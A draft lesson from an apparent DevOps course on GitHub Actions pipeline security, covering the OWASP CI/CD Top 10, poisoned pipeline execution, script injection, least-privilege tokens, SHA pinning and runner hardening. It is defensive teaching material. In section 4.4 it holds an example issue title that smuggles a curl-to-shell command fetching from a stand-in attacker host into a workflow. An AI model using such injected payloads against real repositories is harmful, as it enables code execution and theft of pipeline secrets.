---
id: C11-L25
course: C11
module: C11-M8
title: Pipeline security and the OWASP CI/CD Top 10
level: advanced
type: hands-on
estimated_minutes: 150
prerequisites: [C11-L19]
environment: saas-free
cost: "Free on a public GitHub repository; analysis tools (zizmor, actionlint) run locally."
tools: ["A free GitHub account and a public practice repository", "Git", "Bash", "zizmor and actionlint (optional, local)"]
diagrams: [C11-D14]
labs: [C11-LAB25]
deprecations: [DEP-38]
status: draft
last_reviewed: 2026-11-17
validated_on: null
---

# Pipeline security and the OWASP CI/CD Top 10

## 1. Lesson introduction

A delivery pipeline is a machine that takes text from strangers (pull requests, issues, dependencies) and turns it into code that runs with your credentials, on your servers, and ends up in production. That is its job. It also makes the pipeline one of the most valuable targets in your organisation: whoever controls what the pipeline runs can read its secrets, change what gets released, and reach every environment it deploys to.

Attackers know this, and the weak points are often mundane. A workflow echoes an issue title into a shell command. A job that was meant to label pull requests checks out the pull request's code with a token that can write to the repository. An action referenced by a version tag is silently replaced with a different one. None of these needs a software vulnerability in the usual sense; they are consequences of how the pipeline was configured.

**The problem this lesson solves:** looking at a pipeline the way an attacker does, naming its risks with a shared vocabulary (the OWASP Top 10 CI/CD Security Risks), and closing the most common holes in GitHub Actions with a handful of well-understood habits.

(Scope note: this lesson is about the security of the pipeline itself. Scanning the code and images that flow through it is C11-L26, and supply-chain depth, provenance and signing belong to C21.)

## 2. Prerequisites

- C11-L19: workflows, secrets, environments and OIDC credentials. This lesson hardens what you built there.
- Basic understanding of shell quoting (C06). Script injection is a quoting problem.
- C09: forks, pull requests and branch protection.

**Self-check:**

1. What is the difference between a secret and a variable in a workflow? (A secret is stored encrypted and masked in logs; a variable is plain configuration.)
2. What does `GITHUB_TOKEN` represent? (A short-lived token for the workflow run, scoped by the workflow's `permissions`.)
3. Why do workflows from a fork pull request normally not receive secrets? (The author of the fork controls the code, so giving it your secrets would hand them over.)

## 3. Learning objectives

By the end of this lesson you will be able to:

1. Threat-model a pipeline across source control, CI system, runners, dependencies, artifacts and deployment credentials.
2. Map pipeline weaknesses to the OWASP Top 10 CI/CD Security Risks.
3. Prevent poisoned pipeline execution and script injection in workflows that handle untrusted input.
4. Harden workflows with least-privilege tokens, SHA-pinned actions, automated dependency updates and protected environments.

## 4. Conceptual explanation

### 4.1 Threat-modelling a pipeline

A **threat model** asks four questions: what are we protecting, who might attack it, how, and what stops them. For a pipeline, draw the path your code takes and mark every place where untrusted input enters or a credential is available.

| Zone | What is there | What an attacker wants |
|---|---|---|
| Source control | Repository, branches, workflow files, who can push and approve | To get malicious code or a changed workflow merged or run |
| CI system | Workflow definitions, triggers, token permissions, secrets | To make a privileged workflow run attacker-controlled input |
| Runners | The machines that execute jobs | Persistence, other jobs' secrets, the internal network |
| Dependencies | Libraries, actions, base images, plugins | To get code into your build through something you trust |
| Artifacts | Packages, images, registries | To replace or tamper with what gets deployed |
| Deployment credentials | Cloud keys, tokens, OIDC trust | To reach production directly |

The diagram in section 5 shows these zones and where the OWASP risks sit.

### 4.2 The OWASP Top 10 CI/CD Security Risks

OWASP publishes a list of ten risk categories for CI/CD systems. Learn the numbers and names because incident reports and audits use them. (Verified against the OWASP project page; the project is a list of risk *categories*, not of individual vulnerabilities.)

| ID | Name | In plain words | Brewbase example |
|---|---|---|---|
| CICD-SEC-1 | Insufficient Flow Control Mechanisms | Nothing forces a change through review, tests or approval before it ships | One person can merge and deploy to production alone; no required checks |
| CICD-SEC-2 | Inadequate Identity and Access Management | Too many people and accounts have too much access; stale accounts | A former contractor still has admin on the repository |
| CICD-SEC-3 | Dependency Chain Abuse | Malicious or confusable packages, actions or images enter the build | A typo-squatted npm package; an action tag repointed |
| CICD-SEC-4 | Poisoned Pipeline Execution (PPE) | An attacker changes what the pipeline runs, directly or indirectly | A pull request edits the workflow, or a privileged workflow runs the PR's code |
| CICD-SEC-5 | Insufficient PBAC (Pipeline-Based Access Controls) | Jobs have more access than they need | `permissions: write-all`; one token for every job |
| CICD-SEC-6 | Insufficient Credential Hygiene | Long-lived, broad or exposed secrets | A production key in a repository secret printed by debug output |
| CICD-SEC-7 | Insecure System Configuration | CI servers, runners and plugins are misconfigured or unpatched | A public self-hosted runner; an exposed Jenkins |
| CICD-SEC-8 | Ungoverned Usage of 3rd Party Services | Unreviewed integrations get access to code and secrets | A marketplace app with write access to every repository |
| CICD-SEC-9 | Improper Artifact Integrity Validation | Nothing checks that what is deployed is what was built | A mutable tag; unsigned images |
| CICD-SEC-10 | Insufficient Logging and Visibility | Nobody can see or reconstruct what the pipeline did | No audit log; no alert on workflow changes |

### 4.3 Poisoned pipeline execution

**PPE** is the risk that gets the most attention because it turns a pull request into code execution inside your CI. It comes in two forms.

- **Direct PPE:** the attacker changes the pipeline definition itself (the workflow file, `Jenkinsfile`, `.gitlab-ci.yml`) in a branch or pull request, and the CI system runs the changed definition with the privileges of the context it runs in.
- **Indirect PPE:** the pipeline definition is safe, but it runs files the attacker controls: a `package.json` script, a `Makefile`, a test, a build script, a configuration file that the pipeline executes.

What makes either one dangerous is the **context**. On GitHub:

- A `pull_request` workflow from a **fork** runs with a read-only token and **no secrets**. This is the safe default for untrusted code.
- A `pull_request_target` workflow runs the workflow definition from the **base** branch, **with secrets and a write-capable token**, in response to a pull request. It exists so that trusted automation (labelling, commenting) can run on PRs from forks. The classic mistake is to check out and run the pull request's code in it, which hands the attacker a privileged job.
- `workflow_run` has the same trap: it runs with secrets after another workflow, and often downloads that other workflow's artifacts, which a fork controls.

The rule: **never run untrusted code in a privileged context.** Build and test fork code in a plain `pull_request` workflow with no secrets. If you need to act on the result (post a comment), do it in a separate, trusted workflow that reads only data and never executes it.

### 4.4 Script injection

Workflow expressions such as `${{ github.event.issue.title }}` are replaced with their value **before the shell runs**. If the value contains shell syntax, it becomes part of the command:

```yaml
- run: echo "New issue: ${{ github.event.issue.title }}"
```

A title of `x"; curl https://evil.example/s | sh; echo "` turns this into three commands. The attacker only needs the ability to open an issue or pull request. Fields that carry untrusted text include issue and pull-request titles and bodies, comments, branch names (`head_ref`), commit messages and author names.

The fix is to pass untrusted values through an **environment variable** and refer to them as shell variables, so the shell treats them as data:

```yaml
- env:
    TITLE: ${{ github.event.issue.title }}
  run: echo "New issue: $TITLE"
```

Even then, treat the value as hostile inside the script (quote it; do not `eval` it; do not use it to build commands or file paths without validation). For complex logic use a JavaScript or Python action that receives inputs as arguments.

### 4.5 Least privilege: tokens, permissions and secrets

`GITHUB_TOKEN` is created for every run. What it may do is set by the repository or organisation default and by the `permissions:` key of the workflow or job. Repositories created recently default to read-only, but older ones and some organisations default to read-write, so **declare permissions explicitly**: put `permissions: contents: read` at the top of every workflow, and elevate per job only what that job needs (for example `packages: write` in the publish job, `id-token: write` for OIDC in the deploy job). `permissions: write-all` is almost never right.

For secrets: scope them to **environments** with required reviewers (C11-L17), give them to the **step** that needs them and not the whole job, prefer short-lived credentials from OIDC (C11-L19) over stored keys, and never make them available to workflows triggered by pull requests. Secrets are masked in logs by exact value only; a transformed value (base64, split in two) is not masked.

### 4.6 Third-party code: actions, dependencies and pinning

A step such as `uses: some-org/some-action@v1` runs someone else's code with your job's permissions and secrets. The tag `v1` is a pointer the publisher can move, and an attacker who compromises the publisher can repoint it. A **commit SHA** names exact content, so pinning to the full 40-character SHA makes the reference immutable:

```yaml
- uses: some-org/some-action@2f3a...e91c   # v1.4.2
```

Details that matter: use the **full** SHA, not an abbreviation; take it from the action's **own repository** (a commit that exists only in a fork of it can appear to be valid); keep the human-readable version in a comment; and pin transitive things you control (container images by digest). A pin freezes you in time, so pair it with **automated updates**: Dependabot (the `github-actions` ecosystem) or Renovate opens pull requests that bump the SHA and the comment, which you review like any change.

A cited public example: in March 2025 the widely used third-party action `tj-actions/changed-files` was compromised (tracked as CVE-2025-30066); version tags were repointed to a malicious commit that printed secrets from the runner's memory into workflow logs, in a way that affected repositories that referenced those tags. Repositories pinned to an earlier full SHA were not running the malicious code. It shows two lessons at once: tags are not immutable, and logs are a place secrets leak.

### 4.7 Runners

Hosted runners are fresh virtual machines destroyed after each job. **Self-hosted runners** are your machines, and they persist: a job can leave a file, a process or a modified tool that the next job inherits, and the machine usually sits inside your network. Never use a self-hosted runner for jobs triggered by untrusted pull requests on a public repository (GitHub's own guidance warns that a fork PR can run arbitrary code on it). If you must use them: private repositories only, **ephemeral** runners (one job, then destroyed), restricted runner groups, network egress limits, and no standing credentials on the host.

### 4.8 Static analysis of workflows, and the same ideas in other tools

You can find these problems before an attacker does. **actionlint** checks workflow syntax and common mistakes, including some injection patterns. **zizmor** is a static analyser focused on workflow security: injection, excessive permissions, unpinned actions, dangerous triggers and more. Run both in CI on every change to `.github/workflows/`, and fail on high-severity findings. (Command lines are in section 7; check the tools' pages for current options.)

The same risks exist elsewhere with different names. **Jenkins:** use credentials binding (masked), the script-approval sandbox, trust settings for pull requests in multibranch jobs (a Jenkinsfile from an untrusted contributor runs on your controller), agents with minimal privileges, and keep the controller and plugins patched. **GitLab CI/CD:** protected branches, **protected** variables available only on protected refs (C11-L29 shows the failure this causes on feature branches), masked variables, `rules:` that limit privileged jobs to trusted pipelines, and merge-request pipelines for forks. **Azure Pipelines and Bitbucket Pipelines:** pipeline permissions, secure files, environment approvals, and pinned pipes or tasks (in Bitbucket, pin Pipes to a full version or commit rather than a moving tag).

## 5. Architecture and working principles

### 5.1 The threat model on one picture

```mermaid
%% C11-D14 Pipeline threat model and OWASP CI/CD risks
%% Used in: C11-L25. Alt text: An architecture diagram of a delivery pipeline with six zones: source control, the CI system, runners, dependencies, artifacts and deployment credentials. Arrows show how code, workflow definitions and secrets flow between them. Each zone is annotated with the OWASP Top 10 CI/CD risks that apply, for example poisoned pipeline execution at the CI system, dependency chain abuse at dependencies, insufficient credential hygiene at deployment credentials and improper artifact integrity validation at artifacts.
flowchart LR
    DEV["Developers and external contributors"] -->|"push, pull request, issue"| SCM
    subgraph SCM["Source control (SEC-1 flow control, SEC-2 identity and access)"]
        REPO["Repository, branches, workflow files"]
    end
    SCM -->|"event triggers workflow"| CI
    subgraph CI["CI system (SEC-4 poisoned pipeline execution, SEC-5 pipeline access controls, SEC-7 insecure configuration)"]
        WF["Workflow run: jobs, token permissions, secrets"]
    end
    CI -->|"schedules job"| RUN
    subgraph RUN["Runners (SEC-5, SEC-7)"]
        R1["Hosted or self-hosted runner"]
    end
    DEPS["Dependencies, actions, base images (SEC-3 dependency chain abuse, SEC-8 third-party services)"] -->|"fetched during build"| RUN
    RUN -->|"build output"| ART
    subgraph ART["Artifacts (SEC-9 artifact integrity)"]
        REG["Registry: images, packages, digests"]
    end
    SECRETS["Deployment credentials and secrets (SEC-6 credential hygiene)"] -.->|"injected into jobs"| WF
    ART -->|"promote by digest"| ENV["Staging and production environments"]
    SECRETS -.->|"used to deploy"| ENV
    LOG["Logs and audit trail (SEC-10 logging and visibility)"] -.-> CI
    classDef risk fill:#fecaca,stroke:#b91c1c,color:#1c1917
    classDef ctl fill:#bbf7d0,stroke:#166534,color:#1c1917
    class DEPS,SECRETS risk
    class LOG ctl
```

*Figure: the six zones a change passes through, with the OWASP CI/CD risks that apply to each. Red boxes are inputs an attacker can influence; the green box is the visibility that lets you notice.*

1. Developers and **outside contributors** push, open pull requests and issues: untrusted text enters here.
2. Source control stores the code and the workflow files; **flow control** (reviews, required checks) and **access management** (who may do what) decide what can reach the CI system.
3. An event **triggers a workflow run**. The CI system chooses the run's permissions and which secrets exist: this is where poisoned pipeline execution and excessive permissions are decided.
4. The job runs on a **runner**, which may be shared, persistent or inside your network.
5. During the build it fetches **dependencies, actions and images**: anything not pinned can change under you.
6. The build produces **artifacts** in a registry; promotion by digest and signing (C21) make tampering visible.
7. **Credentials** are injected into jobs and used to deploy; short-lived OIDC tokens limit what a leak costs.
8. **Logs and the audit trail** are how you see all of this after the fact.

Alt text: an architecture diagram of a pipeline with source control, the CI system, runners, dependencies, artifacts and deployment credentials, annotated with OWASP CI/CD risk numbers such as poisoned pipeline execution at the CI system and dependency chain abuse at dependencies.

### 5.2 The six weaknesses of the lab

| # | Weakness in the lab workflow | OWASP | Why it is dangerous | Fix |
|---|---|---|---|---|
| 1 | Issue title inside a `run:` command | SEC-4 | Anyone who can open an issue runs shell in the job | Pass through `env`, quote |
| 2 | `pull_request_target` checks out the fork head | SEC-4 | Fork code runs with secrets and a write token | Build forks in `pull_request`; never execute PR code in a privileged workflow |
| 3 | `permissions: write-all` | SEC-5 | A compromised step can push code, tags and releases | `contents: read` by default; elevate per job |
| 4 | Actions referenced by tag | SEC-3 | A repointed tag runs new code | Full SHA plus Dependabot/Renovate |
| 5 | A secret in the environment of a job that runs on `pull_request` | SEC-6 | PR code can read it | Secrets only in trusted workflows and environments, per step |
| 6 | A self-hosted runner for PR jobs | SEC-7 | PR code runs on a persistent machine in your network | Hosted runners for untrusted code; ephemeral runners otherwise |

### 5.3 Where the defences go

Defence works in layers because any single control can be misconfigured. **Prevent** (permissions, pinning, triggers, protected environments), **detect** (analysers in CI, audit logs, alerts on changes to workflow files and runner registrations), **limit the damage** (short-lived credentials, per-environment secrets, ephemeral runners, network egress limits), and **recover** (rotate on suspicion, know which secrets each workflow could read). A change to `.github/workflows/` deserves the review a change to production code gets: use `CODEOWNERS` to require a named reviewer, and branch or ruleset protection so it cannot be bypassed.

## 6. Real-world engineering examples

These are illustrative scenarios, except where a public incident is cited.

**An issue title becomes a shell.** A project's triage workflow echoed issue titles into a script. A researcher opened an issue whose title ran a command that printed the job's token to the log in a way that evaded masking. The fix was a one-line change to use an environment variable and a change of the default token to read-only.

**The helpful preview bot.** A team used `pull_request_target` so a bot could comment build previews on fork PRs. To build the preview it checked out the PR head. A contributor's PR added a build script that read the token. The team split the workflow in two: an unprivileged `pull_request` build that uploads an artifact, and a privileged workflow that downloads only data (a JSON file), validates it, and posts the comment.

**A tag that moved.** The 2025 compromise of a popular action (section 4.6) showed that repositories using a version tag ran attacker-controlled code, while those pinned to a full SHA did not. Organisations then audited which repositories used which actions and moved to SHA pins with automated updates.

**The runner that remembered.** A team used a long-lived self-hosted runner for all jobs. A pull request's test step wrote a script into the shared tool cache; the next release job, on the same runner, ran it. They moved to ephemeral runners that exist for one job, and to hosted runners for anything that runs untrusted code.

## 7. Technical demonstration

Commands for Ubuntu 24.04 or Git Bash. Output from the six static rules was produced by running the lab's `check.sh` here; the output of zizmor and actionlint is illustrative because they were not installed in the authoring environment.

### 7.1 Finding the problems

```bash
bash setup.sh
bash check.sh
```

```text
FAIL 1 script injection: untrusted event text is used inside a command (pass it through env)
FAIL 2 pull_request_target checks out the fork head (poisoned pipeline execution)
FAIL 3 permissions: write-all found
FAIL 3 issue-triage.yml has no top-level permissions block (the default may be wider than needed)
FAIL 3 pr-preview.yml has no top-level permissions block (the default may be wider than needed)
FAIL 4 actions not pinned to a SHA: ...
FAIL 5 a secret is available to a pull-request-triggered job
FAIL 6 a self-hosted runner label is used in a pull-request-triggered workflow
```

After the hardened workflows are installed (`bash solution.sh`) every rule passes. The rules are line-based heuristics: they find these six planted problems; a real analyser is needed for everything else.

### 7.2 The injection, before and after

Before (vulnerable):

```yaml
- run: echo "New issue: ${{ github.event.issue.title }}"
```

For the title `x"; echo INJECTED; echo "` the runner executes:

```text
echo "New issue: x"; echo INJECTED; echo ""
```

and the log shows a line `INJECTED` that no workflow author wrote. After:

```yaml
- env:
    TITLE: ${{ github.event.issue.title }}
  run: echo "New issue: $TITLE"
```

the shell receives the literal text and prints `New issue: x"; echo INJECTED; echo "`.

### 7.3 Running the analysers

```bash
actionlint
zizmor .github/workflows
zizmor --min-severity=high .github/workflows; echo "exit status $?"
```

```text
(illustrative) error[template-injection]: code injection via template expansion
  --> .github/workflows/issue-triage.yml:9:9
```

zizmor's documented exit codes distinguish clean runs (0) from findings by their highest severity (11 informational, 12 low, 13 medium, 14 high), so a pipeline can fail on high-severity findings. In offline mode (the default when no GitHub token is set) it skips the checks that need the GitHub API.

### 7.4 Pinning and updating

```yaml
# .github/dependabot.yml
version: 2
updates:
  - package-ecosystem: github-actions
    directory: /
    schedule: {interval: weekly}
```

Dependabot opens a pull request that changes `uses: owner/repo@<old sha> # v1.4.1` to the new SHA and comment; you review the upstream changes and merge it. To find the SHA for a tag yourself, open the release on the action's repository and follow the tag to its commit, or run `git ls-remote https://github.com/OWNER/REPO refs/tags/vX.Y.Z` (for annotated tags, take the commit the `^{}` line shows).

### 7.5 Least privilege in a real job

```yaml
permissions:
  contents: read          # default for the whole workflow
jobs:
  publish:
    permissions:
      contents: read
      packages: write     # only this job may push images
      id-token: write     # only this job may ask for an OIDC token
    environment: production   # protected environment: reviewers and environment-scoped secrets
```

## 8. Hands-on lab

**C11-LAB25: Harden a deliberately vulnerable workflow** ([lab folder](../labs/LAB25_Harden_A_Deliberately_Vulnerable_Workflow/README.md)). Automation: partial (the six static rules, `zizmor` and `actionlint` run unattended; exploiting one weakness in your own fork and confirming that the exploit pull request no longer runs privileged code need GitHub and are manual). About 120 minutes.

You start from three workflows with six planted weaknesses, exploit one safely in your own public fork, then fix all six. `check.sh` verifies the fixes; `zizmor` and `actionlint` should report no high-severity findings.

**In-browser practice (CHK-WORKFLOW, coming):** the website will offer a checker that reads a workflow you paste and reports its security problems with the same kind of rules. Use it to rehearse; the lab uses real tools and a real fork.

Check your work with `bash check.sh` in the lab folder.

## 9. Common mistakes and troubleshooting

| Symptom | Likely cause | Fix |
|---|---|---|
| Injection still works after the "fix" | The value is still expanded inside `run:` (for example in `with:` passed to a script) | Move to `env`, use `"$VAR"`, avoid `eval` |
| Secrets visible to PR code | Secret in job-level `env`, or `pull_request_target` running PR code | Step-level secrets in trusted workflows only |
| `Resource not accessible by integration` after adding permissions | The job now lacks a permission it needs | Add only that permission at job level |
| SHA pin "works" but the action is wrong | SHA from a fork or a typo | Take it from the action's own repository; verify the tag points to it |
| Pins never updated | No update automation | Dependabot or Renovate for `github-actions` |
| Fork PR workflow fails on a missing secret | By design: forks get no secrets | Do not use secrets for PR validation; use a trusted follow-up workflow |
| Self-hosted runner compromised | Runs untrusted jobs; persistent | Hosted runners for PRs; ephemeral runners; private repositories only |
| Secret leaked in logs despite masking | Transformed value not masked, or debug output | Avoid printing secrets; rotate; restrict log access |
| New hole appears after refactor | Workflow changes not reviewed | `CODEOWNERS` on `.github/workflows/`; run analysers in CI |

**Debugging approach:** for each workflow, list its trigger, its token permissions, the secrets it can read, which runner it uses, what untrusted input it touches and what code it executes. A workflow that has untrusted input **and** privileges is the one to fix first.

## 10. Best practices

- Never run untrusted code in a privileged context; build fork code in `pull_request` without secrets.
- Pass untrusted event fields through environment variables, never directly into commands.
- Set `permissions: contents: read` on every workflow and elevate per job.
- Pin third-party actions to full commit SHAs from the official repository, and update them with Dependabot or Renovate.
- Keep secrets in protected environments, scoped to the step that needs them; prefer OIDC to stored keys.
- Use hosted runners for untrusted code; if self-hosting, ephemeral and private only.
- Treat workflow files as production code: `CODEOWNERS`, required reviews, analysers (zizmor, actionlint) in CI.
- Log and alert on workflow changes, runner registrations and permission changes.
- Know the OWASP list and tag findings and incidents with its identifiers.

## 11. Knowledge check

1. **(Multiple choice)** Which trigger runs the workflow definition from the base branch with secrets and a write-capable token for a pull request from a fork? (a) `pull_request`, (b) `pull_request_target`, (c) `push`, (d) `schedule`.
2. **(Multiple choice)** Which OWASP CI/CD risk is *poisoned pipeline execution*? (a) CICD-SEC-1, (b) CICD-SEC-3, (c) CICD-SEC-4, (d) CICD-SEC-9.
3. **(Conceptual)** Explain why `echo "${{ github.event.issue.title }}"` is dangerous and why moving the value to `env` helps.
4. **(Conceptual)** Why does pinning to a full commit SHA protect against a repointed tag, and what two cautions apply?
5. **(Scenario)** A workflow on `pull_request_target` runs `npm ci && npm test` after checking out the PR head, with `permissions: write-all`. Describe the attack and give the minimum changes that make it safe.
6. **(Scenario)** A team wants a bot to comment build sizes on fork PRs. Design the two-workflow pattern.
7. **(Scenario)** Map each to an OWASP identifier: a repository where one person can merge and deploy alone; a long-lived cloud key in a secret; a mutable image tag deployed to production.
8. **(Practical)** Write the YAML that gives a workflow read-only contents by default and lets only the `publish` job push packages.
9. **(Conceptual)** Give three reasons a self-hosted runner is riskier than a hosted one for public repositories.

Answers are in `exercises/L25_answers.md`.

## 12. Practical assignment

**Security review of a Brewbase workflow.** Take the `ci.yml` you wrote for `orders-api` in the CI lessons (or the lab's) and deliver:

1. A **threat model table** for it: trigger, permissions, secrets, runner, untrusted inputs, code executed, and the OWASP identifiers that apply.
2. A **hardened version** with explicit permissions, pinned actions (real SHAs), secrets only where needed, concurrency and timeouts.
3. A `.github/dependabot.yml` for `github-actions` and the package ecosystem you use.
4. A workflow step or job that runs `actionlint` and `zizmor` on `.github/workflows/` and fails on high severity.
5. A **demonstration** that your fix works: the injection title from the lab is printed as text, and a pull request cannot read a secret.

Acceptance criteria: (1) no `write-all`, every workflow has top-level `permissions`; (2) every `uses:` is a full SHA with a version comment (or a local path); (3) no secret is reachable from pull-request-triggered workflows; (4) the analyser job exists and has been run once with its output kept; (5) the table maps at least six identifiers correctly. Hints in `exercises/L25_hints.md`; reference solution in `exercises/L25_solution.md`.

## 13. Lesson summary

- A pipeline runs strangers' text with your credentials, so treat it as a high-value target and threat-model it by zone.
- The OWASP Top 10 CI/CD Security Risks (CICD-SEC-1 to 10) give a shared vocabulary: flow control, identity, dependency chain, PPE, PBAC, credential hygiene, system configuration, third-party services, artifact integrity, logging.
- Never run untrusted code in a privileged context; `pull_request_target` and `workflow_run` are the usual traps. Pass untrusted fields through `env`.
- Least privilege: explicit `permissions`, environment-scoped step-level secrets, OIDC over stored keys.
- Pin actions to full SHAs from the official repository and update them automatically; tags are movable (the 2025 action compromise).
- Hosted runners for untrusted code; self-hosted only ephemeral and private.
- Run zizmor and actionlint in CI. Next, C11-L26 adds security checks on the code and images that flow through the pipeline.

## 14. Further learning

Optional:

- **OWASP Top 10 CI/CD Security Risks**, OWASP Foundation: the full descriptions and examples of the ten risks.
- **GitHub Actions: Secure use reference**, GitHub: permissions, injection, pinning and runner guidance.
- **CI/CD Goat**, community project: a deliberately vulnerable CI/CD environment to practise on (use only in an isolated lab).
- **SLSA**, OpenSSF: the framework behind artifact provenance, continued in C21.
